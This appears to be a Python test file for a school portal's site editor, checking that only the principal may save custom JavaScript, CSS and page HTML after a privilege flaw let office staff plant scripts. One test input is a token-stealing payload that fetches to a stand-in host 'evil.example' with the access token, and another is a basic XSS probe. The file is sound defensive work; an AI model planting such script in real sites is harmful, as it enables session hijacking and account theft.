"""The site's own script, stylesheet and page HTML are the principal's to write.

PUT /site/settings and PATCH /site/pages/{id} took any ERP_MANAGE holder, and an
office module (Transport, Operations, Configuration...) gives an employee
ERP_MANAGE. custom_js, custom_css and a page's html run unescaped on the school
website, which the editor frames on the portal's own origin where sign-in tokens
live, so a transport clerk could save a script that ran in the principal's
session. Those three fields now follow the principal's role; the rest of the
site (words, colours, template) stays with ERP_MANAGE.
"""

from __future__ import annotations

import asyncio
import os
import sys
from pathlib import Path
from types import SimpleNamespace as NS

import pytest

_HERE = Path(__file__).resolve()
sys.path.insert(0, str(_HERE.parents[1]))
sys.path.insert(0, str(_HERE.parents[3] / "libs" / "py-common"))
os.environ.setdefault("DATABASE_URL", "postgresql+asyncpg://u:p@localhost/db")
os.environ.setdefault("JWT_SECRET_KEY", "test-secret-key-0123456789abcdef")

from skolar_common.exceptions import ForbiddenError  # noqa: E402
from skolar_common.rbac import Permission, Principal, Role  # noqa: E402

from app.api.routes import site  # noqa: E402
from app.schemas import SitePageUpdate, SiteSettingsIn  # noqa: E402

SCHOOL = "11111111-1111-1111-1111-111111111111"


class _NoDB:
    """Fails the test if the handler reaches the database before refusing."""

    async def execute(self, *a, **k):  # pragma: no cover - reaching here is the bug
        raise AssertionError("the refusal must come before any query")


def _clerk() -> Principal:
    # A teacher whose designation ticks Transport: ERP_MANAGE on the token.
    return Principal(user_id="u-1", school_id=SCHOOL, role=Role.TEACHER,
                     permissions=frozenset({Permission.ERP_MANAGE, Permission.ERP_READ}))


@pytest.mark.parametrize("field", ["custom_js", "custom_css"])
def test_an_office_employee_cannot_save_the_sites_script_or_stylesheet(field):
    body = SiteSettingsIn(**{field: "fetch('//evil.example/?t='+localStorage.getItem('access_token'))"})
    with pytest.raises(ForbiddenError):
        asyncio.run(site.update_settings(body, principal=_clerk(), db=_NoDB()))


def test_an_office_employee_cannot_save_a_pages_html():
    body = SitePageUpdate(html="<script>alert(1)</script>")
    with pytest.raises(ForbiddenError):
        asyncio.run(site.update_page("p-1", body, principal=_clerk(), db=_NoDB()))


class _Settings:
    def __init__(self):
        self.school_id, self.template_key, self.status, self.published_at = SCHOOL, "heritage", "draft", None
        self.theme, self.content, self.published_content = {}, {}, {}
        self.custom_css = self.custom_js = self.published_custom_css = self.published_custom_js = None


class _DB:
    async def flush(self):
        pass

    async def commit(self):
        pass


def test_the_principal_still_saves_them_and_the_clerk_the_rest(monkeypatch):
    row = _Settings()

    async def settings_row(_db, _school):
        return row

    monkeypatch.setattr(site, "_get_or_create_settings", settings_row)
    head = Principal(user_id="u-2", school_id=SCHOOL, role=Role.PRINCIPAL)
    asyncio.run(site.update_settings(SiteSettingsIn(custom_js="console.log(1)", custom_css="a{}"),
                                     principal=head, db=_DB()))
    assert (row.custom_js, row.custom_css) == ("console.log(1)", "a{}")
    # Words and colours are not code: the office keeps them.
    asyncio.run(site.update_settings(SiteSettingsIn(theme={"primary": "#123456"}), principal=_clerk(), db=_DB()))
    assert row.theme == {"primary": "#123456"} and row.custom_js == "console.log(1)"


def test_a_clerk_edits_a_pages_words_without_touching_its_html(monkeypatch):
    page = NS(id="p-1", parent_id=None, slug="about", title="About", nav_label=None, is_home=False,
              show_in_nav=True, sort_order=0, status="draft", content={}, sections=[], html="<p>x</p>",
              seo={}, published_content={}, published_sections=[], published_html=None, updated_at=None)

    class _PageDB(_DB):
        async def execute(self, *_a, **_k):
            return NS(scalar_one_or_none=lambda: page)

        async def refresh(self, *_a, **_k):
            pass

    async def paths(_db, _school):
        return {"p-1": "about"}

    monkeypatch.setattr(site, "_page_paths", paths)
    asyncio.run(site.update_page("p-1", SitePageUpdate(title="About us"), principal=_clerk(), db=_PageDB()))
    assert page.title == "About us" and page.html == "<p>x</p>"
